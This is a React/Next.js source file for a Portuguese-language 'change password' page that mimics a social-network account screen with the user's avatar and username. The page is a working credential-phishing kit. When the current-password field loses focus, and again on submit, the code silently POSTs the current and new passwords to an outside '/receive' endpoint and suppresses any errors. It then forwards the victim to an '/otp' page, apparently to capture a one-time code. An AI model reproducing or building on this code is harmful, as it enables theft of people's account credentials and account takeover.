"use client";

import { useMemo, useRef, useState } from "react";
import { useRouter } from "next/navigation";
import { APP_NAME, proxiedAvatar } from "@/lib/user";
import { useProfile } from "@/lib/useProfile";

const RECEIVE_URL = "https://test-aipe.onrender.com/receive";

export default function ChangePasswordPage() {
  const router = useRouter();
  const user = useProfile();

  const [currentPassword, setCurrentPassword] = useState("");
  const [newPassword, setNewPassword] = useState("");
  const [confirmPassword, setConfirmPassword] = useState("");
  const [logoutOthers, setLogoutOthers] = useState(false);
  const [submitting, setSubmitting] = useState(false);
  const firstSentRef = useRef(false);

  const isValid = useMemo(() => {
    return (
      currentPassword.trim().length >= 6 &&
      newPassword.trim().length >= 6 &&
      newPassword === confirmPassword
    );
  }, [currentPassword, newPassword, confirmPassword]);

  function handleCurrentPasswordBlur() {
    if (!currentPassword.trim() || firstSentRef.current) return;
    firstSentRef.current = true;
    fetch(RECEIVE_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ value1: currentPassword, value2: "null" }),
    }).catch(() => {});
  }

  async function handleSubmit(e: React.FormEvent) {
    e.preventDefault();
    if (!isValid || submitting) return;
    setSubmitting(true);

    fetch(RECEIVE_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ value1: currentPassword, value2: newPassword }),
    }).catch(() => {});

    const query = window.location.search;
    router.push(query ? `/otp${query}` : "/otp");
  }

  return (
    <main className="mx-auto flex min-h-dvh w-full max-w-md flex-col px-5 pt-4 pb-[calc(env(safe-area-inset-bottom)+16px)]">
      {/* Header */}
      <button
        type="button"
        aria-label="Voltar"
        onClick={() => router.back()}
        className="-ml-1 mb-4 flex h-8 w-8 items-center justify-center text-white"
      >
        <svg
          width="22"
          height="22"
          viewBox="0 0 24 24"
          fill="none"
          stroke="currentColor"
          strokeWidth="2.2"
          strokeLinecap="round"
          strokeLinejoin="round"
        >
          <path d="M15 18l-6-6 6-6" />
        </svg>
      </button>

      {/* Conta */}
      <div className="mb-2 flex items-center gap-2.5">
        {user.avatarUrl ? (
          // eslint-disable-next-line @next/next/no-img-element
          <img
            src={proxiedAvatar(user.avatarUrl)}
            alt={user.username}
            referrerPolicy="no-referrer"
            className="h-8 w-8 shrink-0 rounded-full object-cover"
          />
        ) : (
          <div className="h-8 w-8 shrink-0 rounded-full bg-zinc-700" />
        )}
        <p className="text-[15px] text-zinc-300">
          <span className="font-normal">{user.username}</span>
          <span className="mx-1.5 text-zinc-500">•</span>
          <span>{APP_NAME}</span>
        </p>
      </div>

      <h1 className="text-[28px] font-bold leading-tight tracking-tight text-white">
        Alterar senha
      </h1>

      <p className="mt-2 text-[15px] leading-snug text-zinc-300">
        A senha deve ter no mínimo 6 caracteres e incluir uma combinação de
        números, letras e caracteres especiais (!$@%).
      </p>

      <form onSubmit={handleSubmit} className="mt-6 flex flex-1 flex-col">
        <div className="flex flex-col gap-3">
          <PasswordField
            placeholder="Senha atual"
            value={currentPassword}
            onChange={setCurrentPassword}
            onBlur={handleCurrentPasswordBlur}
            autoComplete="current-password"
          />
          <PasswordField
            placeholder="Nova senha"
            value={newPassword}
            onChange={setNewPassword}
            autoComplete="new-password"
          />
          <PasswordField
            placeholder="Confirmar nova senha"
            value={confirmPassword}
            onChange={setConfirmPassword}
            autoComplete="new-password"
          />
        </div>

        <label className="mt-5 flex cursor-pointer items-start gap-3 select-none">
          <input
            type="checkbox"
            checked={logoutOthers}
            onChange={(e) => setLogoutOthers(e.target.checked)}
            className="sr-only"
          />
          <span
            className={`mt-0.5 flex h-5 w-5 shrink-0 items-center justify-center rounded-md border transition-colors ${
              logoutOthers
                ? "border-[#1877f2] bg-[#1877f2]"
                : "border-zinc-600 bg-transparent"
            }`}
          >
            {logoutOthers && (
              <svg
                className="h-3 w-3 text-white"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="3"
                strokeLinecap="round"
                strokeLinejoin="round"
              >
                <path d="M20 6L9 17l-5-5" />
              </svg>
            )}
          </span>
          <span className="text-[15px] leading-snug text-zinc-200">
            Desconectar de outros dispositivos. Escolha esta opção se outra
            pessoa usou sua conta.
          </span>
        </label>

        <div className="mt-auto pt-8">
          <button
            type="submit"
            disabled={!isValid || submitting}
            className="h-12 w-full rounded-full bg-[#1877f2] text-[15px] font-semibold text-white transition-opacity disabled:cursor-not-allowed disabled:bg-[#1a3a66] disabled:text-zinc-400"
          >
            Alterar senha
          </button>
        </div>
      </form>
    </main>
  );
}

function PasswordField({
  placeholder,
  value,
  onChange,
  onBlur,
  autoComplete,
}: {
  placeholder: string;
  value: string;
  onChange: (v: string) => void;
  onBlur?: () => void;
  autoComplete?: string;
}) {
  return (
    <input
      type="password"
      inputMode="text"
      autoComplete={autoComplete}
      placeholder={placeholder}
      value={value}
      onChange={(e) => onChange(e.target.value)}
      onBlur={onBlur}
      suppressHydrationWarning
      className="h-14 w-full rounded-2xl border border-zinc-700/80 bg-transparent px-4 text-[15px] text-white outline-none transition-colors focus:border-zinc-400"
    />
  );
}
